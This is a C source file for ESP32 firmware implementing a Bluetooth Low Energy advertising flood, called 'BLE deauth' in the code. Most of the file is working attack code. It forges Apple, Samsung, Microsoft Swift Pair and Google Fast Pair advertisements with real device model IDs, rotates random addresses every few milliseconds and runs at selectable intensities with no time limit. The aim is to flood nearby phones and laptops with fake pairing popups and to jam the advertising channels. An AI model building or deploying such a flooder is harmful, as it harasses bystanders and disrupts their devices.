/**
 * @file ble_deauth.c
 * @brief BLE advertising flood ("BLE deauth") implementation.
 *
 * State machine (all events below arrive in the Bluedroid BTC task):
 *
 *   ble_begin_cycle()
 *        |  set_rand_addr() + config_adv_data_raw()
 *        v
 *   ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT -> start_advertising()
 *        |
 *        v
 *   ESP_GAP_BLE_ADV_START_COMPLETE_EVT -> arm rotate timer (N ms)
 *        |
 *        v
 *   rotate timer -> stop_advertising()
 *        |
 *        v
 *   ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT -> ble_begin_cycle() (new random address + new payload)
 *
 * Each cycle uses a fresh static random address, so scanners see a brand new
 * device every few milliseconds. The advertising interval is kept at the
 * minimum allowed by the spec (0x20 = 20 ms) and the stop/start churn forces
 * an immediate burst on channels 37, 38 and 39 on every cycle.
 *
 * This is a best-effort interference module. See ble_deauth.h for the honest
 * description of its capabilities and limitations.
 */

#include "ble_deauth.h"

#include <string.h>

#define LOG_LOCAL_LEVEL ESP_LOG_INFO
#include "esp_log.h"
#include "esp_err.h"
#include "esp_system.h"
#include "esp_timer.h"
#include "sdkconfig.h"
#include "status_led.h"

static const char *TAG = "ble_deauth";

#define BLE_DEAUTH_ADV_LEN 31

typedef struct {
    uint16_t rotate_ms;     ///< time between stop/start cycles
    uint16_t adv_interval;  ///< BLE advertising interval in 0.625 ms units
} ble_deauth_intensity_cfg_t;

/// Indexed by intensity (1..4). Index 0 is unused.
static const ble_deauth_intensity_cfg_t s_intensity_cfg[BLE_DEAUTH_INTENSITY_MAX + 1] = {
    [0] = { 100, 0x00A0 },
    [1] = { 250, 0x0190 },  ///< LOW    : 250 ms cycle, 250 ms adv interval (~12 PDUs/s)
    [2] = { 100, 0x00A0 },  ///< MEDIUM : 100 ms cycle, 100 ms adv interval (~30 PDUs/s)
    [3] = {  40, 0x0020 },  ///< HIGH   :  40 ms cycle,  20 ms adv interval (~150 PDUs/s)
    [4] = {  12, 0x0020 },  ///< INSANE :  12 ms cycle,  20 ms adv interval (controller-bound)
};

#ifdef CONFIG_BT_ENABLED

#include "esp_bt.h"
#include "esp_bt_main.h"
#include "esp_gap_ble_api.h"

static bool s_bt_ready = false;
static volatile bool s_running = false;
static volatile uint8_t s_mode = BLE_DEAUTH_MODE_APPLE;
static volatile uint8_t s_intensity = 2;
static volatile uint32_t s_adv_cycles = 0;
static volatile int64_t s_started_us = 0;

static esp_timer_handle_t s_rotate_timer = NULL;
static esp_timer_handle_t s_begin_timer = NULL;

static esp_ble_adv_params_t s_adv_params = {
    .adv_int_min = 0x0020,
    .adv_int_max = 0x0020,
    .adv_type = ADV_TYPE_NONCONN_IND,
    .own_addr_type = BLE_ADDR_TYPE_RANDOM,
    .peer_addr = {0},
    .peer_addr_type = BLE_ADDR_TYPE_PUBLIC,
    .channel_map = ADV_CHNL_ALL,
    .adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY,
};

static inline uint8_t rand_u8(void) {
    return (uint8_t)(esp_random() & 0xFF);
}

static inline uint8_t clamp_intensity(uint8_t intensity) {
    if (intensity < BLE_DEAUTH_INTENSITY_MIN) {
        return BLE_DEAUTH_INTENSITY_MIN;
    }
    if (intensity > BLE_DEAUTH_INTENSITY_MAX) {
        return BLE_DEAUTH_INTENSITY_MAX;
    }
    return intensity;
}

/* -------------------------------------------------------------------------- */
/*                              Payload builders                              */
/* -------------------------------------------------------------------------- */

/**
 * @brief Generic noise: valid flags AD followed by random bytes.
 */
static size_t build_flood(uint8_t *adv, size_t max_len) {
    if (max_len < 4) {
        return 0;
    }
    adv[0] = 0x02;
    adv[1] = 0x01;
    adv[2] = 0x06;
    for (size_t i = 3; i < max_len; i++) {
        adv[i] = rand_u8();
    }
    return max_len;
}

/**
 * @brief Apple Continuity "Proximity Pairing" (0x07) - the AirPods popup.
 *
 * 31 bytes: [len=0x1E][0xFF][0x4C 0x00][0x07][0x19][prefix][model hi][model lo]
 *           [status=0x55][battery][charging+case][lid][color x2][16 random bytes]
 * Layout cross-checked against Flipper's apple_ble_spam_ofw / continuity.c.
 */
static size_t build_apple_proximity(uint8_t *adv) {
    static const uint16_t models[] = {
        0x0E20, /* AirPods Pro */
        0x1420, /* AirPods Pro 2 */
        0x0220, /* AirPods */
        0x0F20, /* AirPods 2 */
        0x1320, /* AirPods 3 */
        0x0620, /* Beats Solo3 */
        0x1020, /* Powerbeats Pro */
        0x0A20, /* Beats Studio Buds-ish */
    };
    uint16_t model = models[esp_random() % (sizeof(models) / sizeof(models[0]))];

    adv[0] = 0x1E;
    adv[1] = 0xFF;
    adv[2] = 0x4C;
    adv[3] = 0x00;
    adv[4] = 0x07; /* Proximity Pairing */
    adv[5] = 0x19; /* continuity payload length (25) */
    adv[6] = 0x01; /* prefix: paired/audio device */
    adv[7] = (uint8_t)(model >> 8);
    adv[8] = (uint8_t)(model & 0xFF);
    adv[9] = 0x55; /* status */
    adv[10] = (uint8_t)(((esp_random() % 10) << 4) | (esp_random() % 10));
    adv[11] = (uint8_t)(((esp_random() % 8) << 4) | (esp_random() % 10));
    adv[12] = rand_u8(); /* lid open counter */
    adv[13] = 0x00;      /* device color */
    adv[14] = 0x00;
    for (int i = 15; i < 31; i++) {
        adv[i] = rand_u8(); /* encrypted payload */
    }
    return 31;
}

/**
 * @brief Apple Continuity "Nearby Action" (0x0F) - "Setup New Device" popups.
 *
 * 11 bytes: [0x0A][0xFF][0x4C 0x00][0x0F][0x05][flags=0xC0][action][3 random]
 */
static size_t build_apple_nearby(uint8_t *adv) {
    static const uint8_t actions[] = {
        0x04, 0x05, 0x07, 0x08, 0x0A, 0x0C, 0x0E, 0x0F,
        0x10, 0x11, 0x12, 0x13, 0x14, 0x15, 0x16, 0x17,
        0x27, 0x00,
    };
    adv[0] = 0x0A;
    adv[1] = 0xFF;
    adv[2] = 0x4C;
    adv[3] = 0x00;
    adv[4] = 0x0F;
    adv[5] = 0x05;
    adv[6] = 0xC0;
    adv[7] = actions[esp_random() % (sizeof(actions) / sizeof(actions[0]))];
    adv[8] = rand_u8();
    adv[9] = rand_u8();
    adv[10] = rand_u8();
    return 11;
}

/**
 * @brief Samsung Easy Setup (company ID 0x0075) - Galaxy Watch / Buds popup.
 *
 * 15 bytes: [0x0E][0xFF][0x75 0x00][01 00 02 00 01 01 FF 00 00 43][watch id]
 */
static size_t build_samsung(uint8_t *adv) {
    static const uint8_t prefix[] = {0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0xFF, 0x00, 0x00, 0x43};
    static const uint8_t watch_ids[] = {
        0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08,
        0x09, 0x0A, 0x0B, 0x0C, 0x11, 0x12, 0x13, 0x14, 0x15,
        0x16, 0x17, 0x18, 0x1B, 0x1C, 0x1D, 0x1E, 0x20,
    };
    adv[0] = 0x0E;
    adv[1] = 0xFF;
    adv[2] = 0x75;
    adv[3] = 0x00;
    memcpy(&adv[4], prefix, sizeof(prefix));
    adv[14] = watch_ids[esp_random() % (sizeof(watch_ids) / sizeof(watch_ids[0]))];
    return 15;
}

/**
 * @brief Microsoft Swift Pair (company ID 0x0006, beacon id 0x03).
 *
 * [flags AD][len][0xFF][0x06 0x00][0x03][0x00][0x80][device name...]
 */
static size_t build_windows(uint8_t *adv, size_t max_len) {
    static const char *names[] = {
        "Surface Pen",
        "Surface Mouse",
        "Xbox Controller",
        "Surface Headphones",
        "Surface Keyboard",
    };
    const char *name = names[esp_random() % (sizeof(names) / sizeof(names[0]))];
    size_t name_len = strlen(name);
    if (name_len > max_len - 10) {
        name_len = max_len - 10;
    }
    adv[0] = 0x02;
    adv[1] = 0x01;
    adv[2] = 0x06;
    adv[3] = (uint8_t)(6 + name_len);
    adv[4] = 0xFF;
    adv[5] = 0x06;
    adv[6] = 0x00;
    adv[7] = 0x03; /* Swift Pair beacon */
    adv[8] = 0x00; /* sub-scenario: pairing */
    adv[9] = 0x80; /* reserved RSSI byte */
    memcpy(&adv[10], name, name_len);
    return 10 + name_len;
}

/**
 * @brief Google Fast Pair: service data on UUID 0xFE2C with a real model ID.
 *        Model IDs are registered with Google, random ones are ignored by Android.
 *
 * 14 bytes: [0x03][0x03][0x2C 0xFE][0x06][0x16][0x2C 0xFE][model x3][0x02][0x0A][tx power]
 */
static size_t build_android(uint8_t *adv) {
    static const uint8_t models[][3] = {
        {0xCD, 0x82, 0x56}, /* Bose NC 700 */
        {0x82, 0x1F, 0x66}, /* JBL Flip 6 */
        {0xF5, 0x24, 0x94}, /* JBL Buds Pro */
        {0x71, 0x8F, 0xA4}, /* JBL Live 300TWS */
        {0x92, 0xBB, 0xBD}, /* Pixel Buds */
        {0x00, 0x00, 0x06}, /* Google Pixel Buds */
        {0xD4, 0x46, 0xA7}, /* Sony WH-1000XM5 */
        {0x2D, 0x7A, 0x23}, /* Sony WF-1000XM4 */
        {0x00, 0x00, 0xF0}, /* Bose QuietComfort 35 II */
        {0x06, 0x00, 0x00}, /* Google Pixel Buds 2 */
    };
    const uint8_t *model = models[esp_random() % (sizeof(models) / sizeof(models[0]))];

    adv[0] = 0x03;
    adv[1] = 0x03;
    adv[2] = 0x2C;
    adv[3] = 0xFE;
    adv[4] = 0x06;
    adv[5] = 0x16;
    adv[6] = 0x2C;
    adv[7] = 0xFE;
    adv[8] = model[0];
    adv[9] = model[1];
    adv[10] = model[2];
    adv[11] = 0x02;
    adv[12] = 0x0A;
    adv[13] = (uint8_t)((int)(esp_random() % 121) - 100); /* TX power -100..+20 dBm */
    return 14;
}

static size_t build_payload(uint8_t mode, uint8_t *adv, size_t max_len) {
    switch (mode) {
    case BLE_DEAUTH_MODE_FLOOD:
        return build_flood(adv, max_len);
    case BLE_DEAUTH_MODE_APPLE:
        return (esp_random() % 4 == 0) ? build_apple_nearby(adv) : build_apple_proximity(adv);
    case BLE_DEAUTH_MODE_SAMSUNG:
        return build_samsung(adv);
    case BLE_DEAUTH_MODE_WINDOWS:
        return build_windows(adv, max_len);
    case BLE_DEAUTH_MODE_ANDROID:
        return build_android(adv);
    case BLE_DEAUTH_MODE_ALL:
    default: {
        switch (esp_random() % 5) {
        case 0: return build_flood(adv, max_len);
        case 1: return build_apple_proximity(adv);
        case 2: return build_apple_nearby(adv);
        case 3: return build_samsung(adv);
        case 4: return (esp_random() & 1) ? build_windows(adv, max_len) : build_android(adv);
        default: return 0;
        }
    }
    }
}

/* -------------------------------------------------------------------------- */
/*                                State machine                               */
/* -------------------------------------------------------------------------- */

static void ble_begin_cycle(void);

static void begin_timer_cb(void *arg) {
    (void)arg;
    ble_begin_cycle();
}

static void restart_begin_timer(uint32_t delay_ms) {
    if (s_begin_timer == NULL) {
        return;
    }
    esp_timer_stop(s_begin_timer);
    esp_timer_start_once(s_begin_timer, (uint64_t)delay_ms * 1000ULL);
}

static void rotate_timer_cb(void *arg) {
    (void)arg;
    if (!s_running) {
        return;
    }
    esp_err_t err = esp_ble_gap_stop_advertising();
    if (err != ESP_OK) {
        /* Advertising not active (or controller busy): retry the cycle. */
        ESP_LOGD(TAG, "stop_advertising: %s", esp_err_to_name(err));
        restart_begin_timer(20);
    }
}

/**
 * @brief Starts one cycle: new random static address + new payload + start adv.
 *        ADV_DATA_RAW_SET_COMPLETE_EVT continues the flow.
 */
static void ble_begin_cycle(void) {
    if (!s_running) {
        return;
    }

    /* Static random address: two most significant bits = 0b11. */
    uint8_t addr[6];
    uint32_t r0 = esp_random();
    uint32_t r1 = esp_random();
    memcpy(addr, &r0, 4);
    addr[4] = (uint8_t)(r1 & 0xFF);
    addr[5] = (uint8_t)(((r1 >> 8) & 0x3F) | 0xC0);

    esp_err_t err = esp_ble_gap_set_rand_addr(addr);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "set_rand_addr failed: %s", esp_err_to_name(err));
        restart_begin_timer(50);
        return;
    }

    uint8_t adv[BLE_DEAUTH_ADV_LEN];
    size_t adv_len = build_payload(s_mode, adv, sizeof(adv));
    if (adv_len == 0 || adv_len > sizeof(adv)) {
        restart_begin_timer(50);
        return;
    }

    err = esp_ble_gap_config_adv_data_raw(adv, (uint32_t)adv_len);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "config_adv_data_raw failed: %s", esp_err_to_name(err));
        restart_begin_timer(50);
        return;
    }
    /* Continues in ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT */
}

static void gap_event_handler(esp_gap_ble_cb_event_t event, esp_ble_gap_cb_param_t *param) {
    switch (event) {
    case ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT: {
        if (!s_running) {
            break;
        }
        if (param->adv_data_raw_cmpl.status != ESP_BT_STATUS_SUCCESS) {
            ESP_LOGW(TAG, "raw adv data rejected (status %d)", (int)param->adv_data_raw_cmpl.status);
            restart_begin_timer(50);
            break;
        }
        uint8_t lvl = clamp_intensity(s_intensity);
        s_adv_params.adv_int_min = s_intensity_cfg[lvl].adv_interval;
        s_adv_params.adv_int_max = s_intensity_cfg[lvl].adv_interval;
        if (esp_ble_gap_start_advertising(&s_adv_params) != ESP_OK) {
            restart_begin_timer(50);
        }
        /* Continues in ESP_GAP_BLE_ADV_START_COMPLETE_EVT */
        break;
    }
    case ESP_GAP_BLE_ADV_START_COMPLETE_EVT: {
        if (param->adv_start_cmpl.status != ESP_BT_STATUS_SUCCESS) {
            if (s_running) {
                ESP_LOGW(TAG, "start advertising failed (status %d)", (int)param->adv_start_cmpl.status);
                restart_begin_timer(50);
            }
            break;
        }
        if (!s_running) {
            /* Stop arrived while the controller was starting: turn it off. */
            esp_ble_gap_stop_advertising();
            break;
        }
        s_adv_cycles++;
        uint8_t lvl = clamp_intensity(s_intensity);
        esp_timer_stop(s_rotate_timer);
        esp_timer_start_once(s_rotate_timer, (uint64_t)s_intensity_cfg[lvl].rotate_ms * 1000ULL);
        break;
    }
    case ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT:
        if (s_running) {
            ble_begin_cycle();
        }
        break;
    default:
        break;
    }
}

static esp_err_t ble_deauth_bt_init(void) {
    if (s_bt_ready) {
        return ESP_OK;
    }

    esp_bt_controller_config_t bt_cfg = BT_CONTROLLER_INIT_CONFIG_DEFAULT();
    esp_err_t err = esp_bt_controller_init(&bt_cfg);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "esp_bt_controller_init: %s", esp_err_to_name(err));
        return err;
    }
    err = esp_bt_controller_enable(ESP_BT_MODE_BLE);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "esp_bt_controller_enable: %s", esp_err_to_name(err));
        return err;
    }
    err = esp_bluedroid_init();
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "esp_bluedroid_init: %s", esp_err_to_name(err));
        return err;
    }
    err = esp_bluedroid_enable();
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "esp_bluedroid_enable: %s", esp_err_to_name(err));
        return err;
    }
    err = esp_ble_gap_register_callback(gap_event_handler);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "esp_ble_gap_register_callback: %s", esp_err_to_name(err));
        return err;
    }
    esp_ble_gap_set_device_name("ESP32-BLE");

    const esp_timer_create_args_t rotate_args = {
        .callback = rotate_timer_cb,
        .arg = NULL,
        .dispatch_method = ESP_TIMER_TASK,
        .name = "ble_rotate",
    };
    const esp_timer_create_args_t begin_args = {
        .callback = begin_timer_cb,
        .arg = NULL,
        .dispatch_method = ESP_TIMER_TASK,
        .name = "ble_begin",
    };

    if ((err = esp_timer_create(&rotate_args, &s_rotate_timer)) != ESP_OK ||
        (err = esp_timer_create(&begin_args, &s_begin_timer)) != ESP_OK) {
        ESP_LOGE(TAG, "esp_timer_create: %s", esp_err_to_name(err));
        return err;
    }

    s_bt_ready = true;
    ESP_LOGI(TAG, "BLE stack initialized (Bluedroid, BLE only)");
    return ESP_OK;
}

/* -------------------------------------------------------------------------- */
/*                                Public API                                  */
/* -------------------------------------------------------------------------- */

const char *ble_deauth_mode_name(uint8_t mode) {
    switch (mode) {
    case BLE_DEAUTH_MODE_FLOOD:   return "FLOOD";
    case BLE_DEAUTH_MODE_APPLE:   return "APPLE";
    case BLE_DEAUTH_MODE_SAMSUNG: return "SAMSUNG";
    case BLE_DEAUTH_MODE_WINDOWS: return "WINDOWS";
    case BLE_DEAUTH_MODE_ANDROID: return "ANDROID";
    case BLE_DEAUTH_MODE_ALL:     return "ALL";
    default:                      return "UNKNOWN";
    }
}

esp_err_t ble_deauth_start(ble_deauth_mode_t mode, uint8_t intensity) {
    if ((uint32_t)mode >= BLE_DEAUTH_MODE_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    intensity = clamp_intensity(intensity);

    esp_err_t err = ble_deauth_bt_init();
    if (err != ESP_OK) {
        return err;
    }

    s_mode = (uint8_t)mode;
    s_intensity = intensity;

    if (s_running) {
        /* Already flooding: new mode/intensity apply from now on. */
        ESP_LOGI(TAG, "reconfigured: mode=%s intensity=%u",
                 ble_deauth_mode_name(s_mode), (unsigned)s_intensity);
        return ESP_OK;
    }

    s_adv_cycles = 0;
    s_started_us = esp_timer_get_time();
    s_running = true;
    status_led_set_ble(true);

    ble_begin_cycle();
    ESP_LOGI(TAG, "started (no time limit): mode=%s intensity=%u",
             ble_deauth_mode_name(s_mode), (unsigned)s_intensity);
    return ESP_OK;
}

esp_err_t ble_deauth_stop(void) {
    if (!s_running) {
        return ESP_OK;
    }
    s_running = false;
    status_led_set_ble(false);

    if (s_rotate_timer != NULL) {
        esp_timer_stop(s_rotate_timer);
    }
    if (s_begin_timer != NULL) {
        esp_timer_stop(s_begin_timer);
    }

    esp_err_t err = esp_ble_gap_stop_advertising();
    ESP_LOGI(TAG, "stopped (cycles=%lu, stop_adv=%s)",
             (unsigned long)s_adv_cycles, esp_err_to_name(err));
    return ESP_OK;
}

void ble_deauth_get_status(ble_deauth_status_t *out) {
    if (out == NULL) {
        return;
    }
    memset(out, 0, sizeof(*out));
    out->running = s_running;
    out->mode = s_mode;
    out->intensity = s_intensity;
    out->adv_cycles = s_adv_cycles;
    out->free_heap = esp_get_free_heap_size();

    if (s_started_us > 0) {
        int64_t delta = esp_timer_get_time() - s_started_us;
        if (delta < 0) {
            delta = 0;
        }
        out->elapsed_s = (uint32_t)(delta / 1000000LL);
    }
}

#else /* !CONFIG_BT_ENABLED */

const char *ble_deauth_mode_name(uint8_t mode) {
    (void)mode;
    return "UNKNOWN";
}

esp_err_t ble_deauth_start(ble_deauth_mode_t mode, uint8_t intensity) {
    (void)mode;
    (void)intensity;
    ESP_LOGW(TAG, "Bluetooth disabled in this build (CONFIG_BT_ENABLED not set)");
    return ESP_ERR_NOT_SUPPORTED;
}

esp_err_t ble_deauth_stop(void) {
    return ESP_OK;
}

void ble_deauth_get_status(ble_deauth_status_t *out) {
    if (out == NULL) {
        return;
    }
    memset(out, 0, sizeof(*out));
    out->free_heap = esp_get_free_heap_size();
}

#endif /* CONFIG_BT_ENABLED */
